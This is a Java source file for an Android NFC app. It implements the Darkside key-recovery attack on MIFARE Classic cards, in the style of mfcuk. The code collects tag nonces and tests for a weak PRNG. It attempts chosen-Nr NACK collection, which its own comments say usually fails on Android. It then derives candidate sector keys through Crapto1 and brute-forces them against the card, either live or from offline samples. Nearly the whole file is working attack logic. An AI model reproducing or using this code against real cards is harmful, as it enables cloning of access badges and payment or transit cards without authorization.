package com.helirfid;

import android.nfc.Tag;
import android.nfc.tech.MifareClassic;
import android.nfc.tech.NfcA;

import java.util.HashSet;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Darkside attack（mfcuk 風格）：在「完全沒有已知金鑰」時嘗試推金鑰。
 *
 * 階段：
 *   1) 反覆送一般 auth 指令（0x60/0x61 + block）收集 tag nonce（Nt）→ 檢查弱 PRNG
 *   2) 送 chosen Nr 取得 NACK（4 bits）→ 組成 ks[8] / par[8][8]
 *   3) Crapto1.lfsrCommonPrefix → 候選狀態 → rollback → 候選金鑰 → 分批驗證（可取消）
 *
 * 注意：第 2 步在標準 Android NFC 堆疊上通常做不到（無法控制 parity/CRC、也讀不到 4-bit NACK），
 * 這時會回報 RAW_UNSUPPORTED，並列出已收集的 nonce 統計。
 */
public class DarksideAttack {

    public interface Progress { void onProgress(String msg); }

    public static class Result {
        public boolean ok;
        public boolean cancelled;
        public String keyA;
        public String keyB;
        public int targetSector;
        public int nonceCount;
        public int uniqueNonces;
        public int verified;
        public String code = "";
        public String message = "";
    }

    private static final ConcurrentHashMap<String, String> VERIFIED = new ConcurrentHashMap<>();

    public static void clearCache() {
        VERIFIED.clear();
    }

    private static final int NONCE_TARGET = 24;
    private static final int BATCH = 24;
    private static final int MAX_VERIFY = 200000;

    private static int toInt(byte[] b, int off) {
        return ((b[off] & 0xFF) << 24) | ((b[off + 1] & 0xFF) << 16)
                | ((b[off + 2] & 0xFF) << 8) | (b[off + 3] & 0xFF);
    }

    private static boolean cancelled(AtomicBoolean c) {
        return c != null && c.get();
    }

    private static Result cancelledResult(Result r) {
        r.cancelled = true;
        r.code = "CANCELLED";
        r.message = "使用者取消（已收集 " + r.nonceCount + " 個 nonce，已驗證 " + r.verified + " 個候選）";
        return r;
    }

    /** 用 chosen Nr 與 NACK 位元嘗試組 ks[8] / par[8][8]（Android 多半做不到） */
    private static boolean collectNackSamples(NfcA nfcA, int block, boolean keyA,
                                               int[] ks, int[][] par, AtomicBoolean cancel) {
        for (int c = 0; c < 8; c++) {
            if (cancelled(cancel)) return false;
            int nr = c << 5;
            byte[] nrBytes = new byte[]{
                    (byte) ((nr >>> 24) & 0xFF), (byte) ((nr >>> 16) & 0xFF),
                    (byte) ((nr >>> 8) & 0xFF), (byte) (nr & 0xFF)};
            try {
                // 先送 auth 指令拿 Nt（確保卡片在 auth 狀態）
                nfcA.transceive(new byte[]{(byte) (keyA ? 0x60 : 0x61), (byte) block});
                byte[] rx = nfcA.transceive(nrBytes);
                if (rx == null || rx.length == 0) return false;
                // 若拿到 NACK（4-bit 回應會被堆疊表示成 1 byte 或以例外處理）
                int nack = rx[0] & 0x0F;
                ks[c] = (nack ^ 0x5) & 0xFF;
                for (int j = 0; j < 8; j++) par[c][j] = (nack >>> j) & 1;
            } catch (Exception e) {
                return false;
            }
        }
        return true;
    }

    /** 離線樣本還原：不碰 NFC 硬體，直接用 DarksideSample 走 common prefix → 候選 → 驗證 */
    public static Result attackOffline(DarksideSample sample, Tag tag, boolean targetKeyA,
                                       AtomicBoolean cancel, Progress p) {
        Result r = new Result();
        if (sample == null) {
            r.code = "BAD_SAMPLE";
            r.message = "樣本為空";
            return r;
        }
        r.targetSector = sample.sector;
        try {
            int uid = sample.uidInt();
            String uidHex = sample.uid;

            if (p != null) p.onProgress("common prefix 還原中…");
            int[] states = DarksideCore.candidates(sample.pfx(), sample.rr(), sample.ks, sample.par);
            if (states.length == 0) {
                r.code = "NOT_FOUND";
                r.message = "common prefix 沒有候選狀態（樣本不足或不一致）";
                return r;
            }

            String[] keys = DarksideCore.keysFromStates(states, sample.nt, uid);
            if (tag == null) {
                r.code = "NO_CARD";
                StringBuilder sb = new StringBuilder();
                sb.append("沒有卡片可驗證；候選 ").append(keys.length).append(" 把：");
                for (int i = 0; i < Math.min(3, keys.length); i++) sb.append(' ').append(keys[i]);
                r.message = sb.toString();
                return r;
            }

            MifareClassic mfc = MifareClassic.get(tag);
            if (mfc == null) {
                r.code = "NOT_CLASSIC";
                r.message = "這張卡不是 MIFARE Classic";
                return r;
            }

            int verified = 0;
            for (int i = 0; i < keys.length && verified < MAX_VERIFY; i++) {
                if (i % BATCH == 0) {
                    if (cancelled(cancel)) { r.verified = verified; return cancelledResult(r); }
                    if (p != null) p.onProgress("已驗證 " + verified + " / " + keys.length + " 個候選");
                }
                String kHex = keys[i];
                String vKey = uidHex + "|" + sample.sector + "|" + (targetKeyA ? "A" : "B") + "|" + kHex;
                if (VERIFIED.containsKey(vKey)) continue;
                verified++;
                byte[] k = NfcUid.fromHex(kHex);
                boolean ok = targetKeyA
                        ? mfc.authenticateSectorWithKeyA(sample.sector, k)
                        : mfc.authenticateSectorWithKeyB(sample.sector, k);
                if (ok) {
                    VERIFIED.put(vKey, "1");
                    r.ok = true;
                    r.verified = verified;
                    r.code = "OK";
                    if (targetKeyA) r.keyA = kHex; else r.keyB = kHex;
                    r.message = "離線樣本還原成功（sector " + sample.sector + " " + (targetKeyA ? "A" : "B")
                            + "，已驗證 " + verified + " 個候選）";
                    return r;
                }
                VERIFIED.put(vKey, "0");
            }

            r.verified = verified;
            r.code = "NOT_FOUND";
            r.message = "離線樣本還原失敗（已驗證 " + verified + " 個候選）";
            return r;
        } catch (Exception e) {
            r.code = "ERROR";
            r.message = "錯誤：" + e.getMessage();
            return r;
        }
    }

    /** 對指定扇區（key A 或 B）做 darkside 攻擊 */
    public static Result attack(Tag tag, int targetSector, boolean targetKeyA,
                                AtomicBoolean cancel, Progress p) {
        Result r = new Result();
        r.targetSector = targetSector;

        MifareClassic mfc = MifareClassic.get(tag);
        NfcA nfcA = NfcA.get(tag);
        if (mfc == null || nfcA == null) {
            r.code = "NOT_CLASSIC";
            r.message = "這張卡不是 MIFARE Classic";
            return r;
        }
        byte[] uidB = tag.getId();
        if (uidB == null || uidB.length < 4) {
            r.code = "NO_UID";
            r.message = "讀不到 UID";
            return r;
        }
        int uid = toInt(uidB, uidB.length - 4);
        String uidHex = NfcUid.hex(uidB);
        int block = mfc.sectorToBlock(targetSector);

        try {
            nfcA.connect();

            // 1) 收集 nonce（一般 auth 指令）
            Set<Integer> nonces = new HashSet<>();
            int weakCount = 0;
            for (int i = 0; i < NONCE_TARGET; i++) {
                if (cancelled(cancel)) { r.nonceCount = i; return cancelledResult(r); }
                if (p != null) p.onProgress("收集 nonce " + (i + 1) + "/" + NONCE_TARGET);
                try {
                    byte[] rx = nfcA.transceive(new byte[]{(byte) (targetKeyA ? 0x60 : 0x61), (byte) block});
                    if (rx == null || rx.length < 4) continue;
                    int nt = toInt(rx, 0);
                    nonces.add(nt);
                    r.nonceCount++;
                    if (Crapto1.validatePrngNonce(nt)) weakCount++;
                } catch (Exception e) {
                    // 失敗就重選卡片（NfcA.transceive 會丟例外）
                    try { nfcA.close(); nfcA.connect(); } catch (Exception ignored) {}
                }
            }
            r.uniqueNonces = nonces.size();

            if (r.nonceCount == 0) {
                r.code = "NONCE";
                r.message = "收集不到 nonce（卡片距離不穩或已鎖）";
                return r;
            }
            if (weakCount == 0) {
                r.code = "NOT_VULNERABLE";
                r.message = "收集 " + r.nonceCount + " 個 nonce，但都不是弱 PRNG（EV1 / 已修正）→ 無法 darkside";
                return r;
            }

            // 2) NACK keystream（chosen Nr）
            if (p != null) p.onProgress("嘗試取得 NACK keystream（chosen Nr）…");
            int[] ks = new int[8];
            int[][] par = new int[8][8];
            boolean got = collectNackSamples(nfcA, block, targetKeyA, ks, par, cancel);
            if (!got) {
                r.code = "RAW_UNSUPPORTED";
                r.message = "Android NFC 無法送出 chosen Nr / 讀取 4-bit NACK（parity/CRC 由堆疊控制）\n"
                        + "→ darkside 需要 PN532 / ACR122U（mfcuk）；已收集 " + r.nonceCount
                        + " 個 nonce（其中 " + weakCount + " 個弱 PRNG）";
                return r;
            }

            // 3) common prefix 還原
            if (p != null) p.onProgress("common prefix 還原中…");
            int[] states = DarksideCore.candidates(0, 0, ks, par);
            if (states.length == 0) {
                r.code = "NOT_FOUND";
                r.message = "common prefix 沒有候選狀態（樣本不足或不一致）";
                return r;
            }

            // 4) 候選 → 金鑰 → 分批驗證
            String[] keys = DarksideCore.keysFromStates(states, 0, uid);
            int verified = 0;
            for (int i = 0; i < keys.length && verified < MAX_VERIFY; i++) {
                if (i % BATCH == 0) {
                    if (cancelled(cancel)) { r.verified = verified; return cancelledResult(r); }
                    if (p != null) p.onProgress("已驗證 " + verified + " / " + keys.length + " 個候選");
                }
                String kHex = keys[i];
                String vKey = uidHex + "|" + targetSector + "|" + (targetKeyA ? "A" : "B") + "|" + kHex;
                if (VERIFIED.containsKey(vKey)) continue;
                verified++;
                byte[] k = NfcUid.fromHex(kHex);
                boolean ok = targetKeyA
                        ? mfc.authenticateSectorWithKeyA(targetSector, k)
                        : mfc.authenticateSectorWithKeyB(targetSector, k);
                if (ok) {
                    VERIFIED.put(vKey, "1");
                    r.ok = true;
                    r.verified = verified;
                    r.code = "OK";
                    if (targetKeyA) r.keyA = kHex; else r.keyB = kHex;
                    r.message = "darkside 成功（sector " + targetSector + " " + (targetKeyA ? "A" : "B")
                            + "，已驗證 " + verified + " 個候選）";
                    return r;
                }
                VERIFIED.put(vKey, "0");
            }

            r.verified = verified;
            r.code = "NOT_FOUND";
            r.message = "darkside 還原失敗（已驗證 " + verified + " 個候選）";
            return r;
        } catch (Exception e) {
            r.code = "ERROR";
            r.message = "錯誤：" + e.getMessage();
            return r;
        } finally {
            try { nfcA.close(); } catch (Exception ignored) {}
        }
    }
}
